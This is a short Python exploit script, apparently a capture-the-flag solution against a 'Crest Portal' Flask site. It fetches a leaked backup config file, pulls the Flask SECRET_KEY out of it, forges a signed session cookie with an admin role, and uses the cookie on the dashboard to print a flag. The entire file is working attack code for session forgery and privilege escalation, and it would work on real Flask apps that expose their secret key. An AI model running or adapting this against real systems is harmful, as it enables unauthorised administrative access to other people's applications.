#!/usr/bin/env python3
"""Exploit Crest Portal's leaked, reused Flask session-signing key."""

import re
import sys

import requests
from flask import Flask


TARGET = "IP-Target"


def forge_session(secret: str) -> str:
    app = Flask(__name__)
    app.secret_key = secret
    serializer = app.session_interface.get_signing_serializer(app)
    if serializer is None:
        raise RuntimeError("could not create Flask session serializer")
    return serializer.dumps({"username": "alice", "role": "admin"})


def main() -> int:
    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else TARGET
    backup = requests.get(base + "/static/backup/config.py.bak", timeout=10)
    backup.raise_for_status()
    match = re.search(r'SECRET_KEY\s*=\s*["\']([^"\']+)["\']', backup.text)
    if not match:
        raise RuntimeError("SECRET_KEY was not found in leaked backup")

    cookie = forge_session(match.group(1))
    response = requests.get(
        base + "/dashboard", cookies={"session": cookie}, timeout=10
    )
    response.raise_for_status()
    flag = re.search(r"crest\{[^}]+\}", response.text)
    if not flag:
        raise RuntimeError("admin dashboard did not expose a flag")
    print(f"[+] FLAG: {flag.group(0)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
